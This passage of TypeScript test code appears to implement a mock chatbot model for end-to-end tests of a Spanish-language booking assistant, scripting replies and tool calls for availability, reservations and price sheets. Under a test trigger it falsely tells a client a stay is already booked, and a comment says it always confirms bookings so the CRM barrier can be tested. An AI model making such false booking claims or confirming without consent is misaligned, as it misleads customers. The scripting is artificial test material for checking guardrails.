      const link = lastText.match(/Enlace para reservar: (\S+)/)?.[1] ?? "";
      if (lastClient.includes("[E2E_STAYS_PROMESA]")) {
        return JSON.stringify({
          action: "reply",
          text: `¡Listo! Ya te reservé la ${names[0]}, quedó reservada a tu nombre.`,
        });
      }
      return JSON.stringify({
        action: "reply",
        text: `¡Sí! Para esas fechas tengo libre: ${names.join(" y ")}.${link ? ` Podés reservar acá: ${link}` : ""}`,
      });
    }
    if (lastText.includes("Fechas cercanas")) {
      const alts = lastText
        .split("\n")
        .filter((l) => /^  • del /.test(l))
        .map((l) => l.slice(4).split(" (enlace")[0]!.trim());
      return JSON.stringify({
        action: "reply",
        text: `Para esas fechas no tengo lugar, pero sí ${alts.join("; ")}. ¿Te sirve alguna?`,
      });
    }
    if (lastText.includes("NO PUDE CONFIRMAR")) {
      return JSON.stringify({
        action: "reply",
        text: "Dejame confirmar la disponibilidad con el equipo y te escribo enseguida.",
      });
    }
    return JSON.stringify({ action: "reply", text: "Para esas fechas no tengo lugar. ¿Querés probar otras?" });
  }
  if (last?.role !== "user" || lastText.startsWith("[")) {
    if (!lastClient.includes("[E2E_STAYS")) return null;
  }

  const dates = [
    ...lastClient.matchAll(/\b(\d{4}-\d{2}-\d{2}|\d{1,2}\/\d{1,2}\/\d{4})\b/g),
  ].map((m) => m[1]!);
  const guests = lastClient.match(/(?:para|somos)\s+(\d{1,2})\b/i)?.[1] ?? lastClient.match(/\b(\d{1,2})\s*personas?\b/i)?.[1];
  if (dates.length >= 2) {
    return JSON.stringify({
      action: "check_stays",
      ranges: [{ check_in: dates[0], check_out: dates[1] }],
      ...(guests ? { guests: Number(guests) } : {}),
      lead_note: "Consulta de disponibilidad (E2E 051)",
    });
  }
  if (/(lugar|disponib|libre)/i.test(foldText(lastClient))) {
    return JSON.stringify({
      action: "reply",
      text: "¡Hola! ¿Para qué fechas (entrada y salida) y cuántas personas son?",
    });
  }
  return null;
}

/* ============================================================
 * 032: herramientas genéricas (flujo de reserva del mcp-mock)
 * ============================================================ */

function lastMatch(re: RegExp, text: string): string | null {
  const all = [...text.matchAll(re)];
  return all.length > 0 ? (all[all.length - 1]![1] ?? null) : null;
}

/** El JSON del resultado de una herramienta genérica (`[HERRAMIENTA] Resultado de «x»…\n{json}`). */
function toolJson(text: string): Record<string, unknown> | null {
  const body = text.split("\n").slice(1).join("\n");
  try {
    const parsed = JSON.parse(body.split("\nIgnoré")[0]!) as unknown;
    return parsed && typeof parsed === "object" ? (parsed as Record<string, unknown>) : null;
  } catch {
    return null;
  }
}

function dispatchGenericTools(
  messages: InMessage[],
  system: string,
  lastUser: string
): string | null {
  if (!system.includes(DYNAMIC_TOOLS_HEADING)) return null;
  const has = (name: string) => system.includes(`### ${name}`);
  const last = messages[messages.length - 1];
  const lastText = last ? textOf(last.content) : "";
  // El draft vigente: el último que aparece en la memoria del prompt o en
  // los resultados de este turno.
  const transcript = messages.map((m) => textOf(m.content)).join("\n");
  const draftId = lastMatch(/"draft_id":"(drf_\d+)"/g, transcript);
  const phone = /El celular del cliente de este chat es (\d+)/.exec(system)?.[1] ?? null;

  if (last?.role === "user" && lastText.startsWith("[HERRAMIENTA]")) {
    if (lastText.includes("Resultado de «start-booking»")) {
      const data = toolJson(lastText);
      const id = typeof data?.draft_id === "string" ? data.draft_id : draftId;
      if (phone && has("set-guest-details")) {
        return JSON.stringify({ action: "use_tool", tool: "set-guest-details", args: { draft_id: id, phone } });
      }
      return JSON.stringify({ action: "reply", text: "¡Genial! Para avanzar necesito tu nombre y apellido, correo, DNI, ciudad y provincia." });
    }
    if (lastText.includes("Resultado de «set-guest-details»") || lastText.includes("Resultado de «show-booking-draft»")) {
      const data = toolJson(lastText);
      const terms = (data?.terms as { url?: string } | undefined)?.url ?? "";
      if (data?.can_confirm === true) {
        const lines = ((data.summary as { lines?: string[] } | undefined)?.lines ?? []).join("\n");
        return JSON.stringify({
          action: "reply",
          text: `Este es el resumen de tu reserva:\n${lines}\n¿Confirmás que la registre?`,
        });
      }
      const missing = ((data?.guest as { missing_labels?: string[] } | undefined)?.missing_labels ?? []).join(", ");
      return JSON.stringify({
        action: "reply",
        text: `¡Genial! Para avanzar necesito: ${missing || "tu conformidad con los términos"}. Los términos y condiciones están acá: ${terms}. ¿Los aceptás?`,
      });
    }
    if (lastText.includes("Resultado de «confirm-booking»")) {
      const data = toolJson(lastText);
      const url = typeof data?.payment_url === "string" ? data.payment_url : "";
      return JSON.stringify({
        action: "reply",
        text: `¡Listo! Tu reserva quedó registrada, pendiente de seña. Pagá la seña acá: ${url}\nSi no se paga, vence sola.`,
      });
    }
    if (lastText.includes("Resultado de «list-house-rules»")) {
      const data = toolJson(lastText);
      const rules = Array.isArray(data?.rules) ? (data.rules as string[]).join(" ") : "";
      return JSON.stringify({ action: "reply", text: `Las normas de la casa: ${rules}` });
    }
    if (lastText.includes("No llamé a «confirm-booking»")) {
      return JSON.stringify({ action: "reply", text: "Perfecto, sin apuro. Cuando quieras me confirmás y la registro." });
    }
    if (lastText.includes("«confirm-booking» YA se ejecutó")) {
      return JSON.stringify({ action: "reply", text: "Tu reserva ya está registrada, pendiente de seña: no hace falta hacer nada más por acá." });
    }
    if (lastText.includes("«confirm-booking» rechazó el pedido") && lastText.includes("no_longer_available")) {
      return JSON.stringify({
        action: "reply",
        text: "Uy, ese alojamiento se ocupó recién para esas fechas y la reserva no se registró. ¿Querés que busque otras opciones?",
      });
    }
    if (/rechazó el pedido|No llamé a|no está habilitada/.test(lastText)) {
      return JSON.stringify({ action: "reply", text: "Dejame revisarlo: ¿me repetís los datos?" });
    }
    return null;
  }

  if (last?.role !== "user") return null;
  const text = lastUser.toLowerCase();

  // «quiero reservar la AC-004 del 2026-11-10 al 2026-11-12 para 4»
  const code = /\b(ac-\d{3})\b/i.exec(lastUser)?.[1];
  const dates = [...lastUser.matchAll(/(\d{4}-\d{2}-\d{2})/g)].map((m) => m[1]);
  if (/reserv/.test(text) && code && dates.length >= 2 && has("start-booking")) {
    const guests = Number(/para (\d+)/.exec(text)?.[1] ?? "2");
    return JSON.stringify({
      action: "use_tool",
      tool: "start-booking",
      args: { property: code.toUpperCase(), check_in: dates[0], check_out: dates[1], guests: String(guests) },
    });
  }

  // Datos del interesado en un solo mensaje.
  const email = /([^\s,]+@[^\s,]+\.[a-z]+)/i.exec(lastUser)?.[1];
  if (email && draftId && has("set-guest-details")) {
    const parts = lastUser.split(",").map((p) => p.trim());
    const pid = /(\d{7,9})/.exec(lastUser)?.[1];
    return JSON.stringify({
      action: "use_tool",
      tool: "set-guest-details",
      args: {
        draft_id: draftId,
        fullname: parts[0],
        email,
        pid,
        city: parts[3] ?? "Córdoba",
        state: (parts[4] ?? "Córdoba").replace(/\.?\s*acepto.*$/i, "").trim(),
        ...(/acepto/i.test(lastUser) ? { terms_accepted: true } : {}),
      },
    });
  }

  // Cualquier respuesta a «¿confirmás?»: un modelo ingenuo confirma SIEMPRE;
  // la barrera del CRM decide si sale.
  if (draftId && /confirm|^s[ií]\b|esper|todav[ií]a/.test(text) && has("confirm-booking")) {
    return JSON.stringify({ action: "use_tool", tool: "confirm-booking", args: { draft_id: draftId, confirmed: true } });
  }

  if (/normas/.test(text) && has("list-house-rules")) {
    return JSON.stringify({ action: "use_tool", tool: "list-house-rules", args: {} });
  }
  return null;
}

/* ---------------- 034: planillas de consulta ---------------- */

const SHEET_STOPWORDS = new Set([
  "cuanto", "cuánto", "sale", "salen", "precio", "precios", "la", "el", "en", "de", "del",
  "por", "que", "qué", "hola", "noche", "temporada", "cabaña", "cabana", "y", "a", "me", "un", "una",
]);

function foldMock(s: string): string {
  return s.normalize("NFD").replace(/\p{Diacritic}/gu, "").toLowerCase();
}

function dispatchSheets(system: string, lastUser: string): string | null {
  if (!system.includes("PLANILLAS DEL NEGOCIO")) return null;
  if (lastUser.startsWith("[PLANILLA]")) {
    const row = lastUser.split("\n").find((l) => l.startsWith("- "));
    return JSON.stringify({
      action: "reply",
      text: row ? `Según nuestra planilla: ${row.slice(2)}` : "No encontré ese dato en la planilla; lo consulto con el equipo.",
    });
  }
  if (!/precio|cu[aá]nto|stock|cupo|sale/i.test(lastUser)) return null;
  const terms = foldMock(lastUser)
    .split(/[^a-z0-9]+/)
    .filter((t) => t.length >= 3 && !SHEET_STOPWORDS.has(t));
  if (terms.length === 0) return null;
  const line = system
    .split("\n")
    .filter((l) => l.startsWith("- "))
    .find((l) => terms.every((t) => foldMock(l).includes(t)));
  if (line) return JSON.stringify({ action: "reply", text: `Según nuestra planilla: ${line.slice(2)}` });
  const sheet = /"sheet":"([^"]+)"/.exec(system)?.[1];
  if (sheet) return JSON.stringify({ action: "search_sheet", sheet, query: terms.join(" ") });
  return null;
}
